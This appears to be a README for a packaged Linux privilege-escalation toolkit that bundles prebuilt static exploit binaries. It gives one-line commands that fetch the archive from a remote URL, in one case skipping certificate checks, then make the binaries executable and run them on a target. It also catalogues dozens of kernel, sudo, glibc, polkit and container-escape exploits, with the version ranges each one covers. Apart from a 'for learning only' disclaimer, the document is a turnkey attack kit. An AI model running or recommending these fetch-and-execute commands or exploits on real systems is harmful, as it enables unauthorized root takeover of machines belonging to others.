# LPE-HOAMHOAM

Collection of Linux LPE exploits, already built static. No compiling on the target, no runtime dependencies. The menu matches the running kernel first, so anything out of range is skipped automatically.

For learning only. The exploits are not mine, they belong to their original authors.

![run.sh menu on a 6.18 kernel, out-of-range entries moved to the skipped list](file/run.sh.jpg)

## Contents

- `run.sh` - menu, kernel filter, prerequisite checks
- `file/` - static exploit binaries
- `file/run.sh.jpg` - menu preview

Two equivalent archives are published at the repo root: `lpe-hoamhoam.tgz` and `lpe-hoamhoam.zip`.

## Run

Fetches whichever archive works on the box, extracts to a temp dir and starts the menu:

One Line Command (wGET)
```bash
wget https://raw.githubusercontent.com/wongalus7/lpe-hoamhoam/refs/heads/main/lpe-hoamhoam.tgz --no-check-certificate && tar xzf lpe-hoamhoam.tgz && rm -rf lpe-hoamhoam.tgz && chmod +x run.sh file/* file/cve-2026-136270-poc/* && ./run.sh
```

```bash
d=$(mktemp -d) && cd "$d" && (command -v curl >/dev/null && D='curl -fsSL' || D='wget -qO-') && { $D https://raw.githubusercontent.com/wongalus7/lpe-hoamhoam/refs/heads/main/lpe-hoamhoam.tgz | tar xz; } || { $D https://raw.githubusercontent.com/wongalus7/lpe-hoamhoam/refs/heads/main/lpe-hoamhoam.zip > a.zip && { command -v unzip >/dev/null && unzip -oq a.zip || python3 -m zipfile -e a.zip . || busybox unzip -oq a.zip; }; } && test -f run.sh && chmod +x run.sh file/* && bash run.sh
```

Already have the archive on the box:

```bash
d=$(mktemp -d) && cd "$d" && tar xzf /tmp/lpe-hoamhoam.tgz && chmod +x run.sh file/* && bash run.sh
```

Zip instead of tgz, same idea:

```bash
d=$(mktemp -d) && cd "$d" && { command -v unzip >/dev/null && unzip -oq /tmp/lpe-hoamhoam.zip || python3 -m zipfile -e /tmp/lpe-hoamhoam.zip . || busybox unzip -oq /tmp/lpe-hoamhoam.zip; } && chmod +x run.sh file/* && bash run.sh
```

No menu:

```bash
./run.sh --all
```

Plan only, nothing executed:

```bash
./run.sh --dry
```

Other flags: `--force` (ignore the kernel filter), `--no-tty` (no password prompt), `-h`.

180 second timeout per exploit, change with `TIMEOUT=60 ./run.sh`. Ctrl-C once skips, twice aborts. If root is obtained the runner stops and lists new setuid files in `/tmp`, `/var/tmp`, `/dev/shm`.

## Requirements

Linux on x86_64, `bash`, coreutils. No compiler.

Archives need `tar` (always present) or `unzip`/`python3`/`busybox` for the zip path. The fetch line needs `curl` or `wget`. `python3 -m zipfile` does not restore modes, which is why `chmod` runs unconditionally afterwards.

Some exploits need kernel modules (`nf_tables`, `overlay`, `rds`, `cls_route`, `ip_tables`). Missing ones are flagged `[!]` and can still be tried after `modprobe`.

## Exploits

`[pw]` means a sudo password is required; those are skipped when running without one.

Netfilter / nf_tables:

| Name | CVE | Kernel | Prereq |
|---|---|---|---|
| nf_tables UAF (obj) | CVE-2023-32233 | 5.1 - 6.3.3 | nf_tables |
| nf_tables UAF (mqueue) | CVE-2022-32250 | 5.13 - 5.18.1 | nf_tables, gcc |
| nf_tables OOB | CVE-2022-1015 | 5.12 - 5.16 | nf_tables |
| nf_tables stack OOB | CVE-2023-0179 | 5.5 - 6.2 | nf_tables |
| nf_tables double-free | CVE-2024-1086 | 5.14 - 6.7 | nf_tables |
| nf_tables type confusion | CVE-2022-34918 | 5.18 - 5.19 | nf_tables |
| nft UAF2 | CVE-2022-2586 | 5.0 - 5.18 | - |
| netfilter OOB (32-bit) | CVE-2021-22555 | 2.6.19 - 5.11 | ip_tables |
| netfilter OOB | CVE-2021-22555 | 2.6.32 - 5.11 | - |
| nf_dup_netdev UAF | CVE-2022-25636 | 5.4 - 5.16.11 | nf_dup_netdev |
| fs_context heap overflow | CVE-2022-0185 | 5.1 - 5.16.1 | nf_tables |
| cls_route UAF | CVE-2022-2588 | 5.12 - 5.19 | cls_route |

Page cache, filesystem, fragments:

| Name | CVE | Kernel | Prereq |
|---|---|---|---|
| DirtyPipe | CVE-2022-0847 | 5.8 - 5.16.11 | - |
| Dirty Pedit | CVE-2026-46331 | 5.18 - 7.1-rc7 | - |
| PACKET_EDIT_MEME | CVE-2026-46331 | 5.18 - 7.1 | Ubuntu |
| DirtyFrag | CVE-2026-43284 | universal | - |
| Fragnesia | CVE-2026-46300 | universal | - |
| Fragnesia v2 | enhanced | universal | - |
| DirtyClone | CVE-2026-43503 | 7.1-rc1 - 7.1-rc4 | - |
| skb_shift | CVE-2026-43503 | 3.9 - 7.1-rc5 | - |
| GRO Flag Loss | CVE-2026-43503 | 3.9 - 7.1-rc5 | - |
| DirtyDecrypt | CVE-2026-31635 | 5.0 - 7.x | - |
| PinTheft | page-cache | 5.0 - 7.x | - |
| pidfd-race | CVE-2026-46333 | 5.0 - 7.x | - |
| CopyFail | CVE-2026-31431 | 5.0 - 7.x | - |
| IPv6 Frag Escape | 6.12.x escape | 6.12.0 - 6.12.999 | la57 CPU flag |
| Bad Epoll | CVE-2026-46242 | 6.12.67 | kptr_restrict=0 |
| overlayfs SUID copy | CVE-2023-0386 | 5.11 - 6.2 | overlay |
| OverlayFS | CVE-2021-3493 | 3.0 - 5.11 | - |
| StackRot | CVE-2023-3269 | 6.1 - 6.4 | at least 2 cores |
| watch_queue OOB | CVE-2022-0995 | 5.8 - 5.16.16 | - |
| ZcopyReaper | CVE-2026-43502 | 4.17 - 7.1-rc3 | rds |

Userspace:

| Name | CVE | Kernel | Prereq |
|---|---|---|---|
| Sudo chroot [pw] | CVE-2025-32463 | universal | sudo 1.9.14 - 1.9.18 |
| Baron Samedit | CVE-2021-3156 | universal | sudo < 1.9.5p2 |
| Looney Tunables | CVE-2023-4911 | universal | glibc 2.34 - 2.38 |
| Sudoedit EDITOR [pw] | CVE-2023-22809 | universal | sudo < 1.9.12p2 |
| Sudo pwfeedback [pw] | CVE-2019-18634 | universal | pwfeedback enabled |
| glibc OUTPUT_CHARSET [pw] | CVE-2026-136270 | universal | glibc <= 2.44, su setuid |
| PwnKit | CVE-2021-4034 | universal | pkexec setuid |
| Polkit D-Bus | CVE-2021-3560 | universal | dbus-send, polkitd |
| Pack2TheRoot | CVE-2026-41651 | universal | dbus-send |
| dirty_sock | CVE-2019-7304 | universal | snapd socket, python3 |

Container:

| Name | CVE | Kernel | Prereq |
|---|---|---|---|
| Docker Socket | escape | universal | docker.sock writable |
| CIFSwitch | CVE-2026-46243 | 5.0 - 7.x | cifs.upcall |
| FUSE OOB | CVE-2026-31694 | 6.15 - 9.x | fusermount3 |

## Filtering

`uname -r` is turned into a numeric key and compared against each entry's range. Out-of-range entries go to a skipped list with the reason. Prerequisites are evaluated too; failures are flagged `[!]`.

Success is detected from output (`uid=0(root)`, `euid=0`, `root shell`) plus the exit code. `124` and `137` count as timeout.

## Caveats

- FUSE OOB writes 24 bytes into the adjacent physical page. Page cache corruption or a panic is possible. Use a VM first.
- `overlayfs-static` serves two CVEs. The runner prints the first record, so on kernels <= 5.11 the CVE label can be wrong; execution still matches the correct range.
- Some exploits write to `/etc/passwd` or drop setuid files. Snapshot the VM.
- A failure does not mean the kernel is safe, the PoC may just be flaky.
- `--force` is for kernels outside the range, at the risk of a panic.
